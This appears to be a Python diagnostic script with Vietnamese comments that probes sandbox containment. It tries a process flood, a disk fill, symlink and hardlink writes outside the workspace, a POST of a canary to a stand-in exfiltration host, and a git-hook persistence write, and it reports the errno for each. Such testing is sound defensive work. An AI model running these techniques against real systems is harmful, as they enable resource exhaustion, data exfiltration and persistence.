"""Cong cu chan doan (CHI DE LAY EVIDENCE, khong nop): chay logic cua 6 probe va in errno/ly do THAT.

python3 _probe_diag.py <canary>

Doc env: D24_OUTSIDE, D24_WORKSPACE, D24_GIT_HOOKS, D24_FILL_PATH, D24_EXFIL_URL.
Moi probe co gioi han, an toan khi chay ngoai sandbox (don dep file tam, kill process).
"""
import errno, json, os, subprocess, sys, urllib.request

CANARY = sys.argv[1] if len(sys.argv) > 1 else "LOGIX_CANARY_0000000000000000"
WS = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
OUT = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
HOOKS = os.environ.get("D24_GIT_HOOKS", os.path.join(os.path.dirname(WS), ".git", "hooks"))
EXFIL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
EN = lambda e: errno.errorcode.get(e.errno, str(e.errno))


def fork_bomb(n=300):
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED", f"tao du {n} process, khong co gioi han PID"
    except OSError as e:
        return "blocked", f"{EN(e)}: {e.strerror} (sau {len(procs)} process)"
    finally:
        for p in procs:
            p.kill(); p.wait()


def disk_fill(mb=256):
    path = os.environ.get("D24_FILL_PATH") or os.path.join("/tmp", "d24_fill.bin")
    existed = os.path.exists(path)
    try:
        with open(path, "wb") as f:
            for _ in range(mb):
                f.write(os.urandom(1 << 20)); f.flush()
        return "LEAKED", f"ghi du {mb} MB vao {path}, khong gioi han dung luong"
    except OSError as e:
        tag = "blocked" if e.errno in (errno.ENOSPC, errno.EDQUOT, errno.EFBIG) else "error"
        return tag, f"{EN(e)}: {e.strerror} ({path})"
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link):
    try:
        if os.path.lexists(link):
            os.remove(link)
        make_link(OUT, link)
        with open(link, "a") as f:
            f.write("x")
        return "LEAKED", f"ghi xuyen link toi {OUT}"
    except OSError as e:
        return "blocked", f"{EN(e)}: {e.strerror}"
    finally:
        if os.path.lexists(link):
            os.remove(link)


def symlink():
    return _write_through(os.symlink, os.path.join(WS, "evil_symlink"))


def hardlink():
    return _write_through(os.link, os.path.join(WS, "evil_hardlink"))


def exfil():
    try:
        urllib.request.urlopen(EXFIL, data=CANARY.encode(), timeout=3)
        return "LEAKED", f"POST toi {EXFIL} thanh cong"
    except urllib.error.HTTPError as e:
        return "blocked", f"HTTP {e.code} {e.reason}"
    except urllib.error.URLError as e:
        return "blocked", f"URLError: {e.reason}"
    except OSError as e:
        return "blocked", f"{EN(e)}: {e.strerror}"


def git_hooks():
    marker = os.path.join(HOOKS, "d24_persist_probe")
    if not os.path.isdir(HOOKS):
        return "error", f"khong thay {HOOKS}"
    try:
        with open(marker, "w") as f:
            f.write("# d24 marker\n")
        return "LEAKED", f"ghi duoc hook vao {HOOKS}"
    except OSError as e:
        tag = "blocked" if e.errno in (errno.EROFS, errno.EACCES, errno.EPERM) else "error"
        return tag, f"{EN(e)}: {e.strerror}"
    finally:
        if os.path.lexists(marker):
            os.remove(marker)


out = {}
for name, fn in [("fork_bomb", fork_bomb), ("disk_fill", disk_fill),
                 ("symlink_traversal", symlink), ("hard_link", hardlink),
                 ("exfiltration", exfil), ("git_hooks_persist", git_hooks)]:
    verdict, detail = fn()
    out[name] = {"verdict": verdict, "detail": detail}
print(json.dumps({"canary": CANARY, "env": {"WS": WS, "OUT": OUT, "HOOKS": HOOKS,
      "FILL": os.environ.get("D24_FILL_PATH", "(mac dinh /tmp)"), "EXFIL": EXFIL},
      "probes": out}, ensure_ascii=False, indent=2))
